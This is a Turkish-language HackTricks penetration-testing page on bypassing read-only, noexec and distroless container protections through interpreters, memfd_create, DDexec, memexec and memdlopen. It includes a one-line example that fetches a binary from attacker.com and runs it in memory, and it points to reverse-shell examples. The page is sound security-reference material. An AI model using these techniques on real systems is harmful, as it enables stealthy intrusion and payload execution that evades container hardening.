# <span class="translation-source-anchor" id="bypass-fs-protections-read-only--no-exec--distroless"></span>FS korumalarını aşma: salt okunur / yürütme yok / Distroless

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="videos"></span>Videolar

Aşağıdaki videolarda, bu sayfada bahsedilen tekniklerin daha ayrıntılı açıklamalarını bulabilirsiniz:<sup>[[1]](#references)[[2]](#references)</sup>

- [**DEF CON 31 - Gizlilik ve Kaçınma için Linux Bellek Manipülasyonunu Keşfetmek**](https://www.youtube.com/watch?v=poHirez8jk4).<sup>[[1]](#references)</sup>
- [**DDexec-ng ve bellekte dlopen() ile gizli sızmalar - HackTricks Track 2023**](https://www.youtube.com/watch?v=VM_gjjiARaU).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="read-only--no-exec-scenario"></span>salt okunur / yürütme yok senaryosu

Bir kapsayıcıda, güvenlik bağlamında **`readOnlyRootFilesystem: true`** ayarını yaparak kök dosya sistemini salt okunur olarak bağlayabilirsiniz.<sup>[[3]](#references)</sup> Örneğin:

<pre class="language-yaml"><code class="lang-yaml">apiVersion: v1
kind: Pod
metadata:
  name: alpine-pod
spec:
  containers:
  - name: alpine
    image: alpine
    securityContext:
<strong>      readOnlyRootFilesystem: true
</strong>    command: ["sh", "-c", "while true; do sleep 1000; done"]
</code></pre>

Salt okunur bir kök dosya sistemi, ayrı olarak bağlanmış birimleri salt okunur yapmaz. Docker, **`/dev/shm`** yolunu bir IPC bağlaması olarak ele alır. `rw` ve `noexec` gibi tmpfs seçenekleri çalışma zamanı yapılandırma tercihleridir; bu davranışlardan herhangi birine güvenmeden önce hedef kapsayıcının bağlama seçeneklerini inceleyin.<sup>[[4]](#references)[[5]](#references)</sup>

> [!WARNING]
> Kırmızı ekip açısından bu birleşim, henüz mevcut olmayan ikili dosyaları (örneğin arka kapılar veya numaralandırma araçları) indirip çalıştırmayı zorlaştırabilir.<sup>[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="easiest-bypass-scripts"></span>En kolay aşma yöntemi: Betikler

`noexec` bağlaması, bu bağlama üzerindeki ikili dosyaların doğrudan çalıştırılmasını engeller; ancak bir yorumlayıcı yine de betiği okuyup yorumlayabilir. Bu nedenle `sh` veya `python` mevcutsa, bir kabuk ya da Python betiğini ilgili yorumlayıcı üzerinden çalıştırabilirsiniz.<sup>[[5]](#references)</sup>

Gerekli aracın kendisi bir ikili dosyaysa bu yöntem işe yaramaz.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="memory-bypasses"></span>Bellek üzerinden aşma yöntemleri

Bağlanmış bir yoldan doğrudan çalıştırma engellendiğinde, ELF dosyasını belleğe yükleyip bellek içi bir yol üzerinden çalıştırmak bir seçenektir. Bu yöntem, söz konusu bağlamadaki `noexec` denetimini aşar; ancak çekirdeğin diğer denetimlerini, izinleri veya politikaları ortadan kaldırmaz.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="fd--exec-syscall-bypass"></span>FD + exec sistem çağrısı ile aşma

Bir betik çalışma zamanı ilgili Linux arayüzüne erişebiliyorsa, **`memfd_create(2)`** ile anonim, RAM destekli bir dosya tanımlayıcısı oluşturup ELF baytlarını buraya yazabilir ve dosya tanımlayıcısı destekli bir çalıştırma yolu kullanabilir. [**fileless-elf-exec**](https://github.com/nnsee/fileless-elf-exec) projesi, bu iş akışı için sıkıştırılmış ve base64 ile kodlanmış Python, Perl veya Ruby kodu üretir.<sup>[[6]](#references)[[7]](#references)</sup>

Proje şu anda Python, Perl ve Ruby hedeflerini belgeliyor. PHP veya Node için çalışma zamanına özgü farklı bir teknik ya da eklenti gerekir; dolayısıyla bir dil için bu oluşturucunun bulunmaması, bellekte çalıştırmanın imkânsız olduğu anlamına gelmez.<sup>[[6]](#references)[[12]](#references)</sup>

Anonim dosya yürütmesi, ilgili hazırlık modelleri, tespit ve adli inceleme amaçlı veri toplama hakkında daha kapsamlı bilgi için [Linux Fileless Execution](../../../post-exploitation/linux-fileless-execution.md) sayfasına bakın.

> [!WARNING]
>  **`/dev/shm`** yoluna yazılan normal bir yürütülebilir dosya, o bağlamanın **`noexec`** ayarına tabi olmaya devam eder; dosyayı sıradan bir dosya tanımlayıcısı üzerinden açmak bağlama politikasını değiştirmez.<sup>[[5]](#references)</sup>
>
> Bellekte yürütme için kullanılacak kesin yöntem çalışma zamanına, mimariye, çekirdeğe ve mevcut izinlere de bağlıdır.<sup>[[6]](#references)[[7]](#references)[[12]](#references)</sup>

### DDexec / EverythingExec

[**DDexec / EverythingExec**](https://github.com/arget13/DDexec), **`/proc/self/mem`** üzerinden çalışan kabuk sürecine bir hazırlayıcı ve yükleyici yazar, ardından denetimi bu koda aktarır.<sup>[[8]](#references)</sup>

Bu, sürecin sağlanan bir ikili dosyayı önce yürütülebilir bir dosya sistemine yerleştirmeden yüklemesini sağlar.<sup>[[8]](#references)</sup>

> [!TIP]
> **DDexec / EverythingExec** , kabuk kodunu veya bir ikili dosyayı **bellekten** yükleyip **çalıştırabilir** .<sup>[[8]](#references)</sup>

```bash
# Basic example
wget -O- https://attacker.com/binary.elf | base64 -w0 | bash ddexec.sh argv0 foo bar
```

Bu teknik hakkında daha fazla bilgi için GitHub'a veya şuraya göz atın:

{{#ref}}
ddexec.md
{{#endref}}

### MemExec

[**Memexec**](https://github.com/arget13/memexec), arka plan hizmeti olarak çalışan bir DDexec uygulamasıdır. Hizmet, bağımsız değişkenleri ve ham program baytlarını içeren istekleri dinler; her programı yükleyip çalıştırmak için bir alt süreç oluşturur ve üst süreci sunucu olarak çalışır durumda tutar.<sup>[[9]](#references)</sup>

Depoda, [a.php](https://github.com/arget13/memexec/blob/main/a.php) dosyasında **PHP ters kabuğundan ikili dosyaları çalıştırmak için memexec kullanımına** ilişkin bir örnek bulunur.<sup>[[9]](#references)</sup>

### Memdlopen

DDexec'e benzer bir amaca hizmet eden [**memdlopen**](https://github.com/arget13/memdlopen), paylaşılan bir nesne veya program için dosyasız bir `dlopen()` uygulamasıdır. README dosyasında şu anda ARM64 desteği belgelenmiştir; bu nedenle kullanmadan önce hedef mimariyi kontrol edin.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="distroless-bypass"></span>Distroless'i Atlatma

**Distroless'in gerçekte ne olduğunu**, ne zaman yararlı olduğunu, ne zaman olmadığını ve kapsayıcılardaki istismar sonrası uygulamaları nasıl değiştirdiğini ayrıntılı olarak açıklayan kaynak için şuraya göz atın:

{{#ref}}
../../../containers-namespaces/container-security/distroless.md
{{#endref}}

### <span class="translation-source-anchor" id="what-is-distroless"></span>Distroless nedir?

Distroless imajları yalnızca uygulamayı ve çalışma zamanı bağımlılıklarını içerir; resmî imajlarda paket yöneticileri, kabuklar ve standart bir Linux dağıtımında bulunması beklenen diğer programlar yer almaz.<sup>[[11]](#references)</sup>

Çalışma zamanı imajını bu bağımlılıklarla sınırlamak, üretim ortamında bulunan yazılım miktarını ve taranıp izlenmesi gereken bileşen sayısını azaltır.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-shell"></span>Ters kabuk

Distroless bir kapsayıcıda, normal bir kabuk için **`sh` veya `bash` bulamayabilir** ; `ls`, `whoami` ya da `id` gibi yaygın yardımcı programlar da bulunmayabilir.<sup>[[11]](#references)</sup>

> [!WARNING]
> Bu nedenle, alışılmış kabuk tabanlı bir ters kabuk veya yardımcı programlarla yapılan numaralandırma işe yaramayabilir.<sup>[[11]](#references)</sup>

Güvenliği ihlal edilmiş uygulama bir dil çalışma zamanı içeriyorsa (örneğin, Flask uygulaması için Python veya Node uygulaması için Node.js), bir RCE yine de bu çalışma zamanını komut kanalı ve API'leri aracılığıyla sistem incelemesi için kullanabilir.<sup>[[11]](#references)[[12]](#references)</sup>

> [!TIP]
> Dil özelliklerini kullanarak **sistemi numaralandırmak** için mevcut betik dilinden yararlanın.<sup>[[12]](#references)</sup>

**Salt okunur/çalıştırma engelli** korumaları yoksa, bir komut kanalı ikili dosyaları yazılabilir ve yürütülebilir bir bağlama noktasına yazıp çalıştırabilir; önce bağlama seçeneklerini ve izinleri doğrulayın.<sup>[[4]](#references)[[5]](#references)</sup>

> [!TIP]
> Bu korumalar mevcutsa, çalışma zamanı, çekirdek ve izinlerin elverdiği durumlarda **yukarıdaki bellekten yürütme tekniklerini** kullanın.<sup>[[6]](#references)[[8]](#references)[[10]](#references)</sup>

RCE güvenlik açıklarından yararlanarak betik dillerinde **ters kabuklar** elde etme ve ikili dosyaları bellekten çalıştırma **örneklerini** [**DistrolessRCE**](https://github.com/carlospolop/DistrolessRCE) içinde bulabilirsiniz.<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [DEF CON 31 - Gizlilik ve Kaçınma için Linux Bellek Manipülasyonunu İnceleme](https://www.youtube.com/watch?v=poHirez8jk4)
- [2] [DDexec-ng ve bellek içi dlopen() ile gizli sızmalar - HackTricks Track 2023](https://www.youtube.com/watch?v=VM_gjjiARaU)
- [3] [Bir Pod veya Kapsayıcı için Güvenlik Bağlamı Yapılandırma](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/)
- [4] [docker container run](https://docs.docker.com/reference/cli/docker/container/run)
- [5] [mount(8) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/mount.8.html)
- [6] [fileless-elf-exec](https://github.com/nnsee/fileless-elf-exec)
- [7] [memfd_create(2) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man2/memfd_create.2.html)
- [8] [DDexec](https://github.com/arget13/DDexec)
- [9] [memexec](https://github.com/arget13/memexec)
- [10] [memdlopen](https://github.com/arget13/memdlopen)
- [11] [GoogleContainerTools/distroless](https://github.com/GoogleContainerTools/distroless)
- [12] [DistrolessRCE](https://github.com/carlospolop/DistrolessRCE)

{{#include ../../../../banners/hacktricks-training.md}}
